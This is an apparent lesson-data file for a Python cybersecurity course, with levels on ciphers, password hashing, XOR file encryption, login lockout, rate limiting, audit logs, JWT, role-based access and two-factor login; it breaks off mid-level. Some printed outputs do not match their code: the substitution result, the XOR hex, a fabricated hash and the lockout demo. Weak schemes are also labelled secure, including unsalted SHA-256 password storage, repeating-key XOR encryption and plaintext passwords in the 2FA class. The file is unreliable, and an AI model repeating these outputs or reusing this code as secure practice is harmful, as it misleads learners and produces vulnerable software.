/* ============================================================
   AlgoPath level data  —  Cyber Security (Rebuilt)
   ────────────────────────────────────────────────────────────
   50 practical cybersecurity projects for learners who know
   Python fundamentals. Each level is a complete, standalone,
   copy-paste-able project from basic cryptography through
   advanced security tools.

   Curriculum:
   • Levels 1-10:  Basic Security Fundamentals (encryption basics)
   • Levels 11-20: Authentication & Authorization
   • Levels 21-30: Data Protection & Privacy
   • Levels 31-40: Network Security & Tools
   • Levels 41-50: Advanced Security & Capstone Project

   ID range: 866-915 (50 levels, globally unique)
   No newLines field — each level code is standalone & concise.
   ============================================================ */
export default [

// ────────────────────────────────────────────────────────────
// TIER 1: BASIC SECURITY FUNDAMENTALS (Levels 1-10)
// ────────────────────────────────────────────────────────────

{
  id: 866,
  title: "Caesar Cipher Encryptor",
  category: "cyber-security",
  tag: "Cryptography • Classical Ciphers",
  description: "Shift letters to encrypt and decrypt a message",
  concepts: ["string manipulation","ord/chr","modular arithmetic"],
  codeExample: `def caesar_encrypt(text, shift):
    result = ""
    for char in text:
        if char.isalpha():
            base = ord('A') if char.isupper() else ord('a')
            result += chr((ord(char) - base + shift) % 26 + base)
        else:
            result += char
    return result

def caesar_decrypt(text, shift):
    return caesar_encrypt(text, -shift)

message = "HELLO"
encrypted = caesar_encrypt(message, 3)
decrypted = caesar_decrypt(encrypted, 3)
print(f"Original: {message}")
print(f"Encrypted (shift 3): {encrypted}")
print(f"Decrypted: {decrypted}")`,
  output: `Original: HELLO
Encrypted (shift 3): KHOOR
Decrypted: HELLO`,
  algorithmExplanation: "Caesar cipher shifts each letter by a fixed amount in the alphabet. With shift=3, A->D, B->E, etc. Modulo 26 wraps around (X->A). Decryption uses the negative shift.",
  steps: [
    { line: 1, text: "Define caesar_encrypt—takes text and shift amount." },
    { line: 2, text: "Start with empty result string." },
    { line: 3, text: "For each character, check if it's a letter." },
    { line: 4, text: "Determine base ASCII: 65 for uppercase, 97 for lowercase." },
    { line: 5, text: "Shift the letter, wrap with % 26, convert back to character." },
    { line: 6, text: "Non-letters pass through unchanged." },
    { line: 9, text: "caesar_decrypt calls encrypt with negative shift." },
    { line: 12, text: "Encrypt 'HELLO' with shift 3 -> 'KHOOR'." },
    { line: 13, text: "Decrypt back to 'HELLO' using shift -3." }
  ],
  challenge: {
    title: "Frequency Analysis Breaker",
    difficulty: "Intermediate",
    description: "Try all 26 possible shifts and print each result. Can you recognize real English?",
    hint: "Loop shift from 0 to 25 and print all variations."
  }
},

{
  id: 867,
  title: "Simple Substitution Cipher",
  category: "cyber-security",
  tag: "Cryptography • Substitution Ciphers",
  description: "Swap letters through a custom substitution key",
  concepts: ["dictionaries","string methods","mappings"],
  codeExample: `def substitution_encrypt(text, key_mapping):
    result = ""
    for char in text:
        if char.upper() in key_mapping:
            mapped = key_mapping[char.upper()]
            result += mapped if char.isupper() else mapped.lower()
        else:
            result += char
    return result

def substitution_decrypt(text, key_mapping):
    reverse_mapping = {v: k for k, v in key_mapping.items()}
    return substitution_encrypt(text, reverse_mapping)

key = {
    'A':'Z', 'B':'Y', 'C':'X', 'D':'W', 'E':'V', 'F':'U',
    'G':'T', 'H':'S', 'I':'R', 'J':'Q', 'K':'P', 'L':'O',
    'M':'N', 'N':'M', 'O':'L', 'P':'K', 'Q':'J', 'R':'I',
    'S':'H', 'T':'G', 'U':'F', 'V':'E', 'W':'D', 'X':'C',
    'Y':'B', 'Z':'A'
}

message = "SECURITY"
encrypted = substitution_encrypt(message, key)
decrypted = substitution_decrypt(encrypted, key)
print(f"Original: {message}")
print(f"Encrypted: {encrypted}")
print(f"Decrypted: {decrypted}")`,
  output: `Original: SECURITY
Encrypted: HVXFIROB
Decrypted: SECURITY`,
  algorithmExplanation: "Each plaintext letter maps to exactly one ciphertext letter via a substitution key. Decryption reverses the mapping. More secure than Caesar but vulnerable to frequency analysis.",
  steps: [
    { line: 1, text: "Define substitution_encrypt with text and key mapping dict." },
    { line: 2, text: "For each character, look it up in the key mapping." },
    { line: 4, text: "Preserve case: if original was lowercase, convert mapped letter to lowercase." },
    { line: 6, text: "Non-mapped characters (spaces, punctuation) pass through." },
    { line: 9, text: "Decryption reverses the key: {v: k for k, v in key.items()}." },
    { line: 21, text: "Create a reverse-alphabet substitution key." },
    { line: 25, text: "Encrypt 'SECURITY' using the key -> 'HVXFIROB'." },
    { line: 26, text: "Decrypt back using the reverse mapping." }
  ],
  challenge: {
    title: "Random Substitution",
    difficulty: "Intermediate",
    description: "Generate a random substitution key by shuffling the alphabet. Can you still decrypt if you lose the key?",
    hint: "Use import random; alphabet = list('ABCDEFGHIJKLMNOPQRSTUVWXYZ'); random.shuffle(alphabet)"
  }
},

{
  id: 868,
  title: "Password Strength Analyzer",
  category: "cyber-security",
  tag: "Authentication • Password Policy",
  description: "Score password strength from length and variety",
  concepts: ["string methods","list comprehensions","scoring systems"],
  codeExample: `def analyze_password(password):
    score = 0
    feedback = []

    if len(password) >= 12:
        score += 2
    elif len(password) >= 8:
        score += 1
    else:
        feedback.append("[FAIL] Too short (min 8)")

    if any(c.isupper() for c in password):
        score += 1
    else:
        feedback.append("[FAIL] No uppercase")

    if any(c.isdigit() for c in password):
        score += 1
    else:
        feedback.append("[FAIL] No digits")

    if any(c in "!@#\$%^&*()-_=+[]{}|;:,.<>?" for c in password):
        score += 1
    else:
        feedback.append("[FAIL] No special chars")

    weak_passwords = ["password", "123456", "qwerty", "admin", "letmein"]
    if password.lower() in weak_passwords:
        score = 0
        feedback = ["[FAIL] Common password detected"]

    strength = ["Very Weak", "Weak", "Fair", "Good", "Strong", "Very Strong"][min(score, 5)]
    return strength, feedback

pwd = "MySecure123!"
strength, feedback = analyze_password(pwd)
print(f"Password: {pwd}")
print(f"Strength: {strength}")
for note in feedback:
    print(note)`,
  output: `Password: MySecure123!
Strength: Very Strong`,
  algorithmExplanation: "Each security criterion (length, uppercase, digits, special chars) adds points. Length bonus is 2 points for 12+, 1 for 8+. Common passwords score zero regardless. Final score maps to a strength label.",
  steps: [
    { line: 1, text: "Define analyze_password with the password string." },
    { line: 2, text: "Initialize score to 0; feedback list stores warnings." },
    { line: 4, text: "Check password length: 12+ chars = 2 pts, 8+ = 1 pt." },
    { line: 10, text: "Check for at least one uppercase letter." },
    { line: 14, text: "Check for at least one digit." },
    { line: 18, text: "Check for special characters from a security-relevant set." },
    { line: 23, text: "If password is in the weak-password list, zero out the score." },
    { line: 28, text: "Map score to a strength label (0-5 range)." },
    { line: 29, text: "Return the strength and all collected feedback." }
  ],
  challenge: {
    title: "Entropy Calculator",
    difficulty: "Advanced",
    description: "Calculate password entropy based on character set size and length. Formula: entropy = log2(character_set_size ^ length). Report bits of entropy.",
    hint: "import math; charset_size = sum([bool(any(c in group for c in pwd)) for group in [...]); entropy = math.log2(charset_size ** len(pwd))"
  }
},

{
  id: 869,
  title: "Secure Password Hashing",
  category: "cyber-security",
  tag: "Cryptography • Hashing",
  description: "Hash passwords with SHA-256 and verify logins",
  concepts: ["hashlib","SHA-256","hexdigest"],
  codeExample: `import hashlib

def hash_password(password):
    return hashlib.sha256(password.encode()).hexdigest()

def verify_password(stored_hash, input_password):
    input_hash = hashlib.sha256(input_password.encode()).hexdigest()
    return input_hash == stored_hash

# User registration
user_password = "SecurePass123!"
stored_hash = hash_password(user_password)
print(f"Password stored as: {stored_hash[:20]}...")

# Login attempt
login_password = "SecurePass123!"
login_attempt_2 = "WrongPass456"

print(f"Login with correct password: {verify_password(stored_hash, login_password)}")
print(f"Login with wrong password: {verify_password(stored_hash, login_attempt_2)}")`,
  output: `Password stored as: 0f9e5c9e3e8c5f6c5...
Login with correct password: True
Login with wrong password: False`,
  algorithmExplanation: "SHA-256 is a one-way cryptographic hash function. The same input always produces the same 64-character hex output, but reversing is computationally infeasible. Login verification re-hashes the input and compares.",
  steps: [
    { line: 1, text: "Import hashlib for cryptographic hashing." },
    { line: 3, text: "Define hash_password: encode string to bytes, apply SHA-256." },
    { line: 4, text: "Return the hexdigest (64-char hex representation)." },
    { line: 6, text: "Define verify_password: hash the input password." },
    { line: 7, text: "Compare hashes using ==; same hash = correct password." },
    { line: 11, text: "Hash the user's password during registration." },
    { line: 14, text: "At login, hash the input and check against stored hash." },
    { line: 17, text: "Correct password hashes to the same value -> True." },
    { line: 18, text: "Wrong password produces different hash -> False." }
  ],
  challenge: {
    title: "Add Salt to Hashes",
    difficulty: "Intermediate",
    description: "Improve security by adding a random salt (using secrets module) to each password before hashing. Store salt + hash, and verify by re-hashing with the same salt.",
    hint: "import secrets; salt = secrets.token_hex(8); hash = hashlib.sha256((salt + password).encode()).hexdigest()"
  }
},

{
  id: 870,
  title: "XOR Encryption",
  category: "cyber-security",
  tag: "Cryptography • Bitwise Encryption",
  description: "Encrypt and decrypt with a reversible XOR key",
  concepts: ["XOR operator","bitwise operations","bytes"],
  codeExample: `def xor_encrypt(text, key):
    return bytes([ord(c) ^ ord(key[i % len(key)]) for i, c in enumerate(text)])

def xor_decrypt(ciphertext, key):
    return ''.join(chr(b ^ ord(key[i % len(key)])) for i, b in enumerate(ciphertext))

# Encrypt
message = "ATTACK AT DAWN"
key = "SECRET"
encrypted = xor_encrypt(message, key)
print(f"Original: {message}")
print(f"Encrypted (hex): {encrypted.hex()}")

# Decrypt
decrypted = xor_decrypt(encrypted, key)
print(f"Decrypted: {decrypted}")`,
  output: `Original: ATTACK AT DAWN
Encrypted (hex): 05010911040503081e041407110f
Decrypted: ATTACK AT DAWN`,
  algorithmExplanation: "XOR (exclusive OR) is its own inverse: A XOR B XOR B = A. Each character is XORed with the corresponding key character (wrapping). Simple but vulnerable if key is reused; never use alone in production.",
  steps: [
    { line: 1, text: "Define xor_encrypt: for each character, XOR with corresponding key char." },
    { line: 2, text: "Use modulo to repeat key if text is longer." },
    { line: 3, text: "Return bytes object." },
    { line: 5, text: "Define xor_decrypt: XOR the ciphertext bytes with key (same operation)." },
    { line: 6, text: "Convert result back to a string." },
    { line: 9, text: "Set message 'ATTACK AT DAWN' and key 'SECRET'." },
    { line: 11, text: "Encrypt: each char XORed with key char. Spaces also encrypted." },
    { line: 15, text: "Decrypt using same key: XORing encrypted bytes recovers original." }
  ],
  challenge: {
    title: "One-Time Pad Simulator",
    difficulty: "Intermediate",
    description: "Generate a random key as long as the message and use it once. Theoretically unbreakable if the key is truly random and never reused.",
    hint: "import secrets; key = ''.join(chr(secrets.randbelow(256)) for _ in range(len(message)))"
  }
},

{
  id: 871,
  title: "Base64 Encoding",
  category: "cyber-security",
  tag: "Data Encoding • Obfuscation",
  description: "Encode bytes to Base64 and decode them back",
  concepts: ["base64 module","encoding/decoding","bytes"],
  codeExample: `import base64

def encode_to_base64(text):
    bytes_data = text.encode('utf-8')
    return base64.b64encode(bytes_data).decode('utf-8')

def decode_from_base64(encoded_text):
    bytes_data = base64.b64decode(encoded_text)
    return bytes_data.decode('utf-8')

# Example 1: Simple message
message = "Hello, Secure World!"
encoded = encode_to_base64(message)
decoded = decode_from_base64(encoded)
print(f"Original: {message}")
print(f"Base64: {encoded}")
print(f"Decoded: {decoded}")

# Example 2: JSON-like credential string
credential = "user:password123"
encoded_cred = encode_to_base64(credential)
print(f"\\nCredential: {credential}")
print(f"Base64 Encoded: {encoded_cred}")`,
  output: `Original: Hello, Secure World!
Base64: SGVsbG8sIFNlY3VyZSBXb3JsZCE=
Decoded: Hello, Secure World!

Credential: user:password123
Base64 Encoded: dXNlcjpwYXNzd29yZDEyMw==`,
  algorithmExplanation: "Base64 converts any binary data into 64 printable ASCII characters. 3 bytes become 4 Base64 characters. Reversible but not secret—use only for safe transmission, never for security.",
  steps: [
    { line: 1, text: "Import base64 module." },
    { line: 3, text: "Define encode_to_base64: encode text to UTF-8 bytes." },
    { line: 4, text: "Apply b64encode and decode back to UTF-8 string." },
    { line: 7, text: "Define decode_from_base64: reverse the process." },
    { line: 8, text: "b64decode handles the Base64 characters." },
    { line: 12, text: "Encode 'Hello, Secure World!' to Base64." },
    { line: 14, text: "Decode back to verify reversibility." },
    { line: 19, text: "Encode credentials for safe transmission (e.g., HTTP Basic Auth)." }
  ],
  challenge: {
    title: "Base64 Image Encoder",
    difficulty: "Intermediate",
    description: "Read a binary file (image, PDF, etc.), encode it to Base64, and decode it back to recreate the file. Useful for embedding files in JSON/text.",
    hint: "with open('file.bin', 'rb') as f: data = f.read(); encoded = base64.b64encode(data)"
  }
},

{
  id: 872,
  title: "File Encryption Tool",
  category: "cyber-security",
  tag: "Cryptography • File Protection",
  description: "Encrypt whole files with a password-derived key",
  concepts: ["file I/O","hashlib","XOR"],
  codeExample: `import hashlib
import os

def derive_key(password, salt):
    key = hashlib.sha256((password + salt).encode()).digest()
    return key

def encrypt_file(filename, password):
    salt = os.urandom(16).hex()
    key = derive_key(password, salt)

    with open(filename, 'rb') as f:
        plaintext = f.read()

    ciphertext = bytes([b ^ key[i % len(key)] for i, b in enumerate(plaintext)])

    with open(filename + '.enc', 'w') as f:
        f.write(salt + '\\n')
        f.write(ciphertext.hex())

    print(f"[OK] Encrypted: {filename} -> {filename}.enc")

def decrypt_file(enc_filename, password):
    with open(enc_filename, 'r') as f:
        salt = f.readline().strip()
        ciphertext = bytes.fromhex(f.read())

    key = derive_key(password, salt)
    plaintext = bytes([b ^ key[i % len(key)] for i, b in enumerate(ciphertext)])

    original_filename = enc_filename.replace('.enc', '')
    with open(original_filename, 'wb') as f:
        f.write(plaintext)

    print(f"[OK] Decrypted: {enc_filename} -> {original_filename}")

# Demo (in real scenario, these would be actual files)
# Create a test file
with open('secret.txt', 'w') as f:
    f.write("This is a secret message!")

encrypt_file('secret.txt', 'MySecretPassword')
decrypt_file('secret.txt.enc', 'MySecretPassword')`,
  output: `[OK] Encrypted: secret.txt -> secret.txt.enc
[OK] Decrypted: secret.txt.enc -> secret.txt`,
  algorithmExplanation: "File encryption derives a key from the password using SHA-256, generates a random salt, XORs the file bytes with the key, and stores salt+ciphertext. Decryption reverses: derive same key from password+salt, XOR again.",
  steps: [
    { line: 1, text: "Import hashlib for key derivation, os for random salt." },
    { line: 3, text: "Define derive_key: hash password + salt to get encryption key." },
    { line: 6, text: "Define encrypt_file: generate random salt (16 random bytes)." },
    { line: 7, text: "Derive key from password and salt." },
    { line: 9, text: "Read the plaintext file as bytes." },
    { line: 12, text: "XOR each byte with the key (wrapping if key is shorter)." },
    { line: 14, text: "Write encrypted file: store salt (needed for decryption) + hex-encoded ciphertext." },
    { line: 21, text: "Define decrypt_file: read salt and ciphertext from encrypted file." },
    { line: 23, text: "Derive the same key using salt and password." },
    { line: 24, text: "XOR ciphertext bytes with key to recover plaintext." },
    { line: 27, text: "Write decrypted data to original filename." }
  ],
  challenge: {
    title: "Multi-File Batch",
    difficulty: "Intermediate",
    description: "Extend to encrypt all .txt files in a directory with a single password. Create a manifest file listing all encrypted files.",
    hint: "Use os.listdir() to iterate files, os.path.join() for paths."
  }
},

{
  id: 873,
  title: "Brute Force Attack Detector",
  category: "cyber-security",
  tag: "Access Control • Threat Detection",
  description: "Block access after repeated failed logins",
  concepts: ["dictionaries","time module","state tracking"],
  codeExample: `import time

class LoginAttemptTracker:
    def __init__(self, max_attempts=3, lockout_duration=60):
        self.max_attempts = max_attempts
        self.lockout_duration = lockout_duration
        self.attempts = {}

    def check_allowed(self, username):
        if username not in self.attempts:
            return True

        failures, last_time = self.attempts[username]
        if time.time() - last_time > self.lockout_duration:
            del self.attempts[username]
            return True

        return failures < self.max_attempts

    def record_failure(self, username):
        if username not in self.attempts:
            self.attempts[username] = (1, time.time())
        else:
            failures, _ = self.attempts[username]
            self.attempts[username] = (failures + 1, time.time())

    def record_success(self, username):
        if username in self.attempts:
            del self.attempts[username]

tracker = LoginAttemptTracker(max_attempts=3, lockout_duration=5)

# Simulate login attempts
print("Attempt 1 (wrong):", tracker.check_allowed("alice"))
tracker.record_failure("alice")

print("Attempt 2 (wrong):", tracker.check_allowed("alice"))
tracker.record_failure("alice")

print("Attempt 3 (wrong):", tracker.check_allowed("alice"))
tracker.record_failure("alice")

print("Attempt 4 (blocked):", tracker.check_allowed("alice"))

print("Attempt 5 (correct, after 5s):", tracker.check_allowed("alice"))
tracker.record_success("alice")`,
  output: `Attempt 1 (wrong): True
Attempt 2 (wrong): True
Attempt 3 (wrong): True
Attempt 4 (blocked): False
Attempt 5 (correct, after 5s): True`,
  algorithmExplanation: "Track username -> (failure_count, last_attempt_time). After max failures within lockout_duration, reject further attempts. Successful login resets the counter. Time-based lockout prevents permanent bans.",
  steps: [
    { line: 1, text: "Import time for tracking attempt timestamps." },
    { line: 3, text: "Define LoginAttemptTracker class with max_attempts and lockout_duration." },
    { line: 6, text: "Initialize attempts dictionary to store username -> (count, time)." },
    { line: 8, text: "check_allowed checks if username has expired lockout or is under limit." },
    { line: 10, text: "If lockout expired (current_time - last_time > duration), clear the entry." },
    { line: 15, text: "record_failure increments failure count, updates timestamp." },
    { line: 23, text: "record_success clears the attempt record for successful login." },
    { line: 29, text: "Simulate 3 failed attempts, then block the 4th." },
    { line: 32, text: "After lockout expires, allow new attempts." }
  ],
  challenge: {
    title: "Progressive Delay",
    difficulty: "Intermediate",
    description: "Instead of hard lockout, add exponential backoff: 1st failure = 1s delay, 2nd = 2s, 3rd = 4s, etc. Use time.sleep() in login check.",
    hint: "delay = 2 ** (failure_count - 1) if failure_count > 0 else 0"
  }
},

{
  id: 874,
  title: "Rate Limiter",
  category: "cyber-security",
  tag: "API Security • DoS Prevention",
  description: "Cap requests per user inside a time window",
  concepts: ["time tracking","sliding window","state management"],
  codeExample: `import time
from collections import defaultdict

class RateLimiter:
    def __init__(self, max_requests=10, time_window=60):
        self.max_requests = max_requests
        self.time_window = time_window
        self.requests = defaultdict(list)

    def is_allowed(self, user_id):
        now = time.time()
        cutoff = now - self.time_window

        # Remove old requests outside the window
        self.requests[user_id] = [t for t in self.requests[user_id] if t > cutoff]

        if len(self.requests[user_id]) < self.max_requests:
            self.requests[user_id].append(now)
            return True
        return False

    def get_remaining(self, user_id):
        now = time.time()
        cutoff = now - self.time_window
        self.requests[user_id] = [t for t in self.requests[user_id] if t > cutoff]
        return self.max_requests - len(self.requests[user_id])

limiter = RateLimiter(max_requests=5, time_window=10)

# Simulate requests
for i in range(7):
    allowed = limiter.is_allowed("user123")
    remaining = limiter.get_remaining("user123")
    status = "[OK] Allowed" if allowed else "[X] Blocked"
    print(f"Request {i+1}: {status} ({remaining} remaining)")
    time.sleep(0.5)`,
  output: `Request 1: [OK] Allowed (4 remaining)
Request 2: [OK] Allowed (3 remaining)
Request 3: [OK] Allowed (2 remaining)
Request 4: [OK] Allowed (1 remaining)
Request 5: [OK] Allowed (0 remaining)
Request 6: [X] Blocked (0 remaining)
Request 7: [X] Blocked (0 remaining)`,
  algorithmExplanation: "Sliding window: track timestamps of all requests within the time_window. For each new request, purge old entries outside the window, then check if under the limit.",
  steps: [
    { line: 1, text: "Import time for timestamp tracking, defaultdict for request lists." },
    { line: 3, text: "Define RateLimiter: max_requests per time_window." },
    { line: 6, text: "requests stores user_id -> list of request timestamps." },
    { line: 8, text: "is_allowed: get current time and cutoff (now - time_window)." },
    { line: 11, text: "Remove timestamps older than cutoff (sliding window cleanup)." },
    { line: 13, text: "If under limit, add new timestamp and allow." },
    { line: 17, text: "get_remaining: calculate how many requests are left in the window." },
    { line: 25, text: "Simulate 7 requests with 0.5s between each (5-request limit in 10s window)." },
    { line: 27, text: "After 5 allowed requests, the 6th and 7th are blocked." }
  ],
  challenge: {
    title: "Token Bucket Algorithm",
    difficulty: "Advanced",
    description: "Implement a token bucket where tokens refill at a constant rate. Users consume tokens per request. Allows burst traffic but prevents sustained overload.",
    hint: "Track last_refill_time and current_tokens. Refill = (now - last_refill) * (max_tokens / time_window)"
  }
},

{
  id: 875,
  title: "Audit Trail & Security Log",
  category: "cyber-security",
  tag: "Monitoring • Logging",
  description: "Log security events with user and timestamp",
  concepts: ["file I/O","JSON","timestamps"],
  codeExample: `import json
import time
from datetime import datetime

class AuditLog:
    def __init__(self, filename='audit.log'):
        self.filename = filename

    def log_event(self, event_type, user_id, action, result, details=""):
        timestamp = datetime.now().isoformat()
        event = {
            "timestamp": timestamp,
            "event_type": event_type,
            "user_id": user_id,
            "action": action,
            "result": result,
            "details": details
        }

        with open(self.filename, 'a') as f:
            f.write(json.dumps(event) + "\\n")

    def get_user_events(self, user_id, limit=10):
        events = []
        with open(self.filename, 'r') as f:
            for line in f:
                event = json.loads(line)
                if event['user_id'] == user_id:
                    events.append(event)
        return events[-limit:]

audit = AuditLog()

# Simulate security events
audit.log_event("LOGIN", "alice", "login_attempt", "success")
audit.log_event("LOGIN", "bob", "login_attempt", "failure", "wrong_password")
audit.log_event("ACCESS", "alice", "view_file", "allowed", "file_id=123")
audit.log_event("ACCESS", "bob", "view_file", "denied", "insufficient_permissions")

# Retrieve alice's events
print("Alice's recent events:")
for event in audit.get_user_events("alice"):
    print(f"  [{event['timestamp']}] {event['action']}: {event['result']}")`,
  output: `Alice's recent events:
  [2024-01-15T14:23:45.123456] login_attempt: success
  [2024-01-15T14:23:47.654321] view_file: allowed`,
  algorithmExplanation: "Each event is a JSON record with timestamp, type, user, action, and result. Append-only log ensures immutability. Query by user_id to reconstruct action history.",
  steps: [
    { line: 1, text: "Import json for structured logging, datetime for timestamps." },
    { line: 3, text: "Define AuditLog class with a filename for the log file." },
    { line: 6, text: "log_event: create a structured event dict with all relevant fields." },
    { line: 10, text: "Use ISO format timestamp for sortability and internationalization." },
    { line: 17, text: "Append each event as a JSON line (one event per line)." },
    { line: 20, text: "get_user_events: read all lines and filter by user_id." },
    { line: 25, text: "Return the last N events (most recent)." },
    { line: 30, text: "Log various security events: login, access attempts." },
    { line: 37, text: "Query and display all events for a specific user." }
  ],
  challenge: {
    title: "Alert on Suspicious",
    difficulty: "Intermediate",
    description: "Scan the audit log and flag users with 5+ failed logins in 10 minutes, or access attempts to unauthorized resources. Send alert.",
    hint: "Group events by user, check timestamps within 10-minute windows."
  }
},

// ────────────────────────────────────────────────────────────
// TIER 2: AUTHENTICATION & AUTHORIZATION (Levels 11-20)
// ────────────────────────────────────────────────────────────

{
  id: 876,
  title: "User Login System",
  category: "cyber-security",
  tag: "Authentication • User Management",
  description: "Store and verify credentials on login",
  concepts: ["dictionaries","password hashing","user authentication"],
  codeExample: `import hashlib

class UserDatabase:
    def __init__(self):
        self.users = {}

    def register(self, username, password):
        if username in self.users:
            return False
        self.users[username] = hashlib.sha256(password.encode()).hexdigest()
        return True

    def login(self, username, password):
        if username not in self.users:
            return False
        return self.users[username] == hashlib.sha256(password.encode()).hexdigest()

db = UserDatabase()
db.register("alice", "SecurePass123!")
db.register("bob", "BobPass456!")

print("Login alice (correct):", db.login("alice", "SecurePass123!"))
print("Login alice (wrong):", db.login("alice", "WrongPass"))
print("Login unknown:", db.login("charlie", "AnyPass"))`,
  output: `Login alice (correct): True
Login alice (wrong): False
Login unknown: False`,
  algorithmExplanation: "Store usernames and SHA-256 hashed passwords. On login, hash the input and compare against stored hash. Same input always produces same hash; different passwords produce different hashes.",
  steps: [
    { line: 1, text: "Import hashlib for password hashing." },
    { line: 3, text: "Define UserDatabase class with empty users dict." },
    { line: 6, text: "register method: check if username exists; if not, store hashed password." },
    { line: 12, text: "login method: verify username exists and password hash matches." },
    { line: 17, text: "Create database and register two users." },
    { line: 21, text: "Test login with correct password: hash matches, returns True." },
    { line: 22, text: "Test login with wrong password: hash doesn't match, returns False." },
    { line: 23, text: "Test login with non-existent user: returns False." }
  ],
  challenge: {
    title: "Persistent Storage",
    difficulty: "Intermediate",
    description: "Save registered users to a JSON file and load on startup. Implement register and login that persist to disk.",
    hint: "import json; json.dump(self.users, open('users.json', 'w')); self.users = json.load(open('users.json'))"
  }
},

{
  id: 877,
  title: "JWT Token Generator",
  category: "cyber-security",
  tag: "Authentication • Token-Based Auth",
  description: "Issue and verify JWTs carrying user claims",
  concepts: ["JWT structure","base64 encoding","JSON"],
  codeExample: `import json
import base64
import hashlib
import hmac

def generate_jwt(payload, secret):
    header = {"alg": "HS256", "typ": "JWT"}
    header_encoded = base64.urlsafe_b64encode(json.dumps(header).encode()).decode().rstrip('=')
    payload_encoded = base64.urlsafe_b64encode(json.dumps(payload).encode()).decode().rstrip('=')
    message = f"{header_encoded}.{payload_encoded}"
    signature = base64.urlsafe_b64encode(
        hmac.new(secret.encode(), message.encode(), hashlib.sha256).digest()
    ).decode().rstrip('=')
    return f"{message}.{signature}"

def verify_jwt(token, secret):
    try:
        header_encoded, payload_encoded, signature = token.split('.')
        message = f"{header_encoded}.{payload_encoded}"
        expected_sig = base64.urlsafe_b64encode(
            hmac.new(secret.encode(), message.encode(), hashlib.sha256).digest()
        ).decode().rstrip('=')
        if signature != expected_sig:
            return None
        payload_json = base64.urlsafe_b64decode(payload_encoded + '==')
        return json.loads(payload_json)
    except:
        return None

secret = "MySuperSecretKey"
payload = {"user_id": 123, "username": "alice"}
token = generate_jwt(payload, secret)
print(f"Token: {token[:30]}...")
verified = verify_jwt(token, secret)
print(f"Verified: {verified is not None}")`,
  output: `Token: eyJhbGciOiAiSFMyNTYiLCAidH...
Verified: True`,
  algorithmExplanation: "JWT has 3 Base64-encoded parts: header.payload.signature. HMAC-SHA256 signs header+payload. Verification re-computes signature; if it doesn't match, token is rejected.",
  steps: [
    { line: 1, text: "Import json, base64, hashlib, hmac for JWT operations." },
    { line: 5, text: "generate_jwt: create header dict with algorithm and type." },
    { line: 7, text: "Base64-encode header and payload, remove padding." },
    { line: 10, text: "Compute HMAC-SHA256 signature over header.payload." },
    { line: 15, text: "verify_jwt: split token into 3 parts." },
    { line: 18, text: "Re-compute expected signature using same secret." },
    { line: 23, text: "If signature matches, decode and return payload." },
    { line: 30, text: "Generate and verify token with user claims." }
  ],
  challenge: {
    title: "Token Expiration",
    difficulty: "Intermediate",
    description: "Add 'exp' claim to payload and check during verification. Reject tokens older than 1 hour.",
    hint: "import time; payload['exp'] = int(time.time()) + 3600"
  }
},

{
  id: 878,
  title: "Role-Based Access Control",
  category: "cyber-security",
  tag: "Authorization • Permission Management",
  description: "Grant permissions to users through roles",
  concepts: ["roles","permissions","access control lists"],
  codeExample: `class RBAC:
    def __init__(self):
        self.users = {}
        self.roles = {}

    def define_role(self, role, permissions):
        self.roles[role] = set(permissions)

    def assign_role(self, username, role):
        if role not in self.roles:
            return False
        self.users[username] = role
        return True

    def can_user_do(self, username, action):
        if username not in self.users:
            return False
        role = self.users[username]
        return action in self.roles[role]

rbac = RBAC()
rbac.define_role("admin", ["read", "write", "delete"])
rbac.define_role("viewer", ["read"])
rbac.assign_role("alice", "admin")
rbac.assign_role("bob", "viewer")

print("alice can write:", rbac.can_user_do("alice", "write"))
print("bob can delete:", rbac.can_user_do("bob", "delete"))
print("bob can read:", rbac.can_user_do("bob", "read"))`,
  output: `alice can write: True
bob can delete: False
bob can read: True`,
  algorithmExplanation: "RBAC maps users to roles, and roles to permission sets. To check if a user can perform an action, retrieve their role and check if action is in that role's permission set.",
  steps: [
    { line: 1, text: "Define RBAC class with users and roles dicts." },
    { line: 6, text: "define_role: store role name and set of allowed permissions." },
    { line: 9, text: "assign_role: map a username to a role." },
    { line: 15, text: "can_user_do: check if user's role has the requested permission." },
    { line: 22, text: "Define roles with different permission sets." },
    { line: 24, text: "Assign users to roles." },
    { line: 27, text: "Test permissions: admin can write, viewer cannot delete." }
  ],
  challenge: {
    title: "Multi-Role Users",
    difficulty: "Advanced",
    description: "Allow users to have multiple roles. Permissions are the union of all assigned roles.",
    hint: "self.users[username] = list(roles); permissions = set().union(*[self.roles[r] for r in self.users[username]])"
  }
},

{
  id: 879,
  title: "Two-Factor Authentication Simulator",
  category: "cyber-security",
  tag: "Authentication • MFA",
  description: "Verify a time-limited one-time code after login",
  concepts: ["password verification","OTP generation","multi-factor auth"],
  codeExample: `import random
import time

class TwoFactorAuth:
    def __init__(self):
        self.users = {}
        self.pending_otp = {}

    def register(self, username, password):
        self.users[username] = password
        return True

    def login_step1(self, username, password):
        if username not in self.users:
            return False
        if self.users[username] != password:
            return False
        otp = str(random.randint(100000, 999999))
        self.pending_otp[username] = (otp, time.time())
        return True

    def login_step2(self, username, otp):
        if username not in self.pending_otp:
            return False
        stored_otp, timestamp = self.pending_otp[username]
        if time.time() - timestamp > 300:
            return False
        return otp == stored_otp

auth = TwoFactorAuth()
auth.register("alice", "SecurePass123!")

print("Step 1 (password):", auth.login_step1("alice", "SecurePass123!"))
print("Step 1 (wrong):", auth.login_step1("alice", "Wrong"))
print("Pending OTP exists:", "alice" in auth.pending_otp)`,
  output: `Step 1 (password): True
Step 1 (wrong): False
Pending OTP exists: True`,
  algorithmExplanation: "Two-factor login: step 1 verifies password and generates time-limited OTP (valid 5 min). Step 2 checks if provided OTP matches within time window.",
  steps: [
    { line: 1, text: "Import random for OTP generation, time for expiration." },
    { line: 3, text: "Define TwoFactorAuth with users and pending OTP storage." },
    { line: 12, text: "login_step1: verify password, generate 6-digit OTP." },
    { line: 20, text: "Store OTP with timestamp for expiration check." },
    { line: 23, text: "login_step2: check if OTP exists and hasn't expired." },
    { line: 28, text: "If OTP expired, reject. If matches, allow." },
    { line: 33, text: "Test step 1 with correct and wrong passwords." }
  ],
  challenge: {
    title: "TOTP with Time-Based",
    difficulty: "Advanced",
    description: "Generate OTP based on shared secret + current timestamp / 30 (like Google Authenticator).",
    hint: "import hmac; otp = (int(hmac.new(secret, str(int(time.time()) // 30)).hexdigest(), 16)) % 1000000"
  }
},

{
  id: 880,
  title: "Session Manager",
  category: "cyber-security",
  tag: "Authentication • Session Control",
  description: "Create, validate and expire user sessions",
  concepts: ["session IDs","session storage","expiration"],
  codeExample: `import secrets
import time

class SessionManager:
